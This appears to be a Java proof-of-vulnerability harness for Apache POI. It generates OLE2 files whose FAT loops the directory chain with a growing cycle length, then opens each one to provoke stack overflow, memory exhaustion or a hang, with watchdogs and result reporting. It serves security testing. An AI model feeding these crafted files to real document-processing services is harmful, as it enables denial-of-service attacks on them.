package io.github.ssc_fort.pov.poi;

import org.apache.poi.poifs.filesystem.POIFSFileSystem;

import java.io.ByteArrayInputStream;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;

/**
 * Standalone runner for the OLE2/POIFS cyclic-block-chain PoV. It escalates the cycle length from
 * the smallest crafted file, consuming (opening with POIFS) each, until one of three failure
 * conditions ends the run:
 * (1) a StackOverflowError, (2) an OutOfMemoryError -- NOT caught, they crash the JVM; or
 * (3) the {@link #TIMEOUT_MILLIS} deadline -- a watchdog prints "timeout reached" and stops.
 *
 * Here "depth" is the directory-chain cycle length. On a hardened POI the open is rejected quickly
 * (the loop is swallowed as an Exception and escalation continues), so the likely outcome is the
 * timeout.
 *
 * Run: mvn -q compile exec:java
 */
public final class Main {
    public static final long TIMEOUT_MILLIS = 60_000; // one minute

    private Main() {}

    static volatile int curLevel = 0;
    static volatile String errType = null;     // FQN of the FIRST caught exception
    static volatile int errLevel = 0;          // level at which it was first seen
    static volatile String errPhase = null;    // "generation" or "consumption"
    static volatile String errStack = null;    // bounded stacktrace of the first caught exception
    static volatile boolean anySuccess = false;

    // A stacktrace bounded to 30 frames (+ cause head). A deep-recursion exception can carry tens of
    // thousands of frames; printing it whole floods the log and gets shredded by run-all-povs' tail
    // cap. Bounding guarantees the trace is small enough to always survive.
    static String boundedStack(Throwable t) {
        StringBuilder sb = new StringBuilder(String.valueOf(t));
        StackTraceElement[] st = t.getStackTrace();
        int lim = Math.min(st.length, 30);
        for (int i = 0; i < lim; i++) sb.append("\n\tat ").append(st[i]);
        if (st.length > lim) sb.append("\n\t... ").append(st.length - lim).append(" more frame(s)");
        Throwable c = t.getCause();
        if (c != null) sb.append("\nCaused by: ").append(c);
        return sb.toString();
    }

    // Remember the FIRST caught exception so reportEndState() can always re-emit it.
    static void recordError(String phase, int level, Throwable e) {
        if (errType == null) { errType = e.getClass().getName(); errLevel = level; errPhase = phase; errStack = boundedStack(e); }
    }

    // Re-emitted at the very end (by the watchdog) so it ALWAYS survives run-all-povs's tail cap: the
    // reached level, the first exception's bounded stacktrace, and a classifier line. Whenever ANY
    // exception occurred it is reported here -- as `other error:` if no level ever consumed cleanly
    // (=> other-error verdict), else as `note:` (verdict stays timeout/crash, but the exception that
    // ended escalation is still visible and drives review).
    static void reportEndState() {
        System.out.println("reached level " + curLevel);
        if (errType != null) {
            System.out.println("--- other exception stacktrace started here --- ");
            System.out.println("at input level " + errLevel + " (" + errPhase + ")");
            System.out.println(errStack);
            System.out.println("--- other exception stacktrace ends here --- ");
            if (!anySuccess)
                System.out.println("other error: " + errType + " (first seen at level " + errLevel + ", " + errPhase + ")");
            else
                System.out.println("note: " + errType + " first seen at level " + errLevel + " (" + errPhase + "); earlier level(s) consumed cleanly");
        }
        System.out.flush();
    }

    public static void main(String[] args) {
        // allocation-free hard kill: fires at TIMEOUT+3s even if the watchdog's own println cannot
        // allocate under a heap/GC explosion or a blocked stdout pipe.
        Thread killer = new Thread(() -> {
            try { Thread.sleep(TIMEOUT_MILLIS + 3_000L); } catch (InterruptedException e) { return; }
            Runtime.getRuntime().halt(3);
        }, "killer");
        killer.setDaemon(true); killer.start();

        Thread watchdog = new Thread(() -> {
            try { Thread.sleep(TIMEOUT_MILLIS); } catch (InterruptedException e) { return; }
            System.out.println("timeout reached"); reportEndState();
            System.out.flush();
            Runtime.getRuntime().halt(3);
        }, "timeout");
        watchdog.setDaemon(true); watchdog.start();

        // an uncaught SOF/OOM (an Error, not an Exception -> not caught below) crashes the JVM; print
        // its FQN (+ bounded stack) reliably at crash time so it survives run-all-povs' tail.
        Thread.setDefaultUncaughtExceptionHandler((thr, t) -> {
            System.out.println("terminal exception: " + t.getClass().getName());
            System.out.println(boundedStack(t));
            System.out.flush();
        });

        java.util.Set<String> reportedExceptions = new java.util.HashSet<>();
        for (int depth = 1; ; depth++) {
            curLevel = depth;
            System.out.printf("input at level %,d started%n", depth); System.out.flush();
            String phase = "generation";
            try {
                long beforeGeneration = System.nanoTime();
                byte[] input = generate(depth);
                long afterGeneration = System.nanoTime();
                phase = "consumption";
                consume(input);
                anySuccess = true;
                long afterConsumption = System.nanoTime();
                System.out.printf("input at level %,d is %,d bytes, generated in %,dms and consumed in %,dms%n",
                        depth, input.length,
                        (afterGeneration - beforeGeneration) / 1000,
                        (afterConsumption - afterGeneration) / 1000);
            } catch (Exception e) {
                // benign per-depth exception in generation OR consumption: capture the first one and
                // print a BOUNDED stacktrace once per distinct type (marker-wrapped, tagged w/ level).
                recordError(phase, depth, e);
                if (reportedExceptions.add(e.getClass().getName())) {
                    System.out.println("--- other exception stacktrace started here --- ");
                    System.out.println("at input level " + depth + " (" + phase + ")");
                    System.out.println(boundedStack(e));
                    System.out.println("--- other exception stacktrace ends here --- ");
                    System.out.flush();
                }
            }
        }
    }

    private static final int SECTOR = 512, DIR_ENTRY = 128;

    private static final int FREESECT = 0xFFFFFFFF, ENDOFCHAIN = 0xFFFFFFFE, FATSECT = 0xFFFFFFFD, NOSTREAM = 0xFFFFFFFF;

    // generate some potentially vulnerable input at a given depth level (a cyclic CFB directory chain)
    static byte[] generate(int depth) {
        int cycleLen = Math.max(1, depth);
        int nSectors = 1 + cycleLen;                     // sector 0 = FAT, 1..cycleLen = dir
        byte[] file = new byte[SECTOR * (1 + nSectors)];
        ByteBuffer buf = ByteBuffer.wrap(file).order(ByteOrder.LITTLE_ENDIAN);

        buf.put(new byte[]{(byte) 0xD0, (byte) 0xCF, (byte) 0x11, (byte) 0xE0,
                           (byte) 0xA1, (byte) 0xB1, (byte) 0x1A, (byte) 0xE1});   // signature
        buf.position(24);
        buf.putShort((short) 0x003E);   // minor version
        buf.putShort((short) 0x0003);   // major version (512-byte sectors)
        buf.putShort((short) 0xFFFE);   // byte order
        buf.putShort((short) 0x0009);   // sector shift
        buf.putShort((short) 0x0006);   // mini sector shift
        buf.position(44);
        buf.putInt(1);                  // number of FAT sectors
        buf.putInt(1);                  // first directory sector location
        buf.putInt(0);                  // transaction signature
        buf.putInt(0x00001000);         // mini stream cutoff
        buf.putInt(ENDOFCHAIN);         // first mini FAT sector
        buf.putInt(0);                  // number of mini FAT sectors
        buf.putInt(ENDOFCHAIN);         // first DIFAT sector
        buf.putInt(0);                  // number of DIFAT sectors
        buf.position(76);
        buf.putInt(0);                  // DIFAT[0] = FAT sector 0
        for (int i = 1; i < 109; i++) buf.putInt(FREESECT);

        int fatOff = SECTOR;                                    // sector 0
        ByteBuffer fat = ByteBuffer.wrap(file, fatOff, SECTOR).order(ByteOrder.LITTLE_ENDIAN);
        int entries = SECTOR / 4;
        int[] fatVals = new int[entries];
        for (int i = 0; i < entries; i++) fatVals[i] = FREESECT;
        fatVals[0] = FATSECT;
        for (int k = 1; k <= cycleLen; k++) fatVals[k] = (k < cycleLen) ? (k + 1) : 1;   // cycle
        for (int i = 0; i < entries; i++) fat.putInt(fatVals[i]);

        writeRootDirectory(file, SECTOR * 2);                   // sector 1 = first directory sector
        return file;
    }

    private static void writeRootDirectory(byte[] file, int off) {
        byte[] entry = new byte[DIR_ENTRY];
        ByteBuffer e = ByteBuffer.wrap(entry).order(ByteOrder.LITTLE_ENDIAN);
        byte[] name = "Root Entry".getBytes(StandardCharsets.UTF_16LE);
        e.put(name);
        e.position(64);
        e.putShort((short) (name.length + 2));   // name length incl null
        e.put((byte) 5);                         // object type: root storage
        e.put((byte) 1);                         // color: black
        e.putInt(NOSTREAM);                      // left
        e.putInt(NOSTREAM);                      // right
        e.putInt(NOSTREAM);                      // child
        e.position(116);
        e.putInt(ENDOFCHAIN);                    // mini-stream start
        e.putLong(0L);                           // stream size
        System.arraycopy(entry, 0, file, off, DIR_ENTRY);
    }

    // consumes some generated input
    static void consume(byte[] input) throws Exception {
        try (POIFSFileSystem fs = new POIFSFileSystem(new ByteArrayInputStream(input))) {
            fs.getRoot().getEntryNames();
        }
    }
}
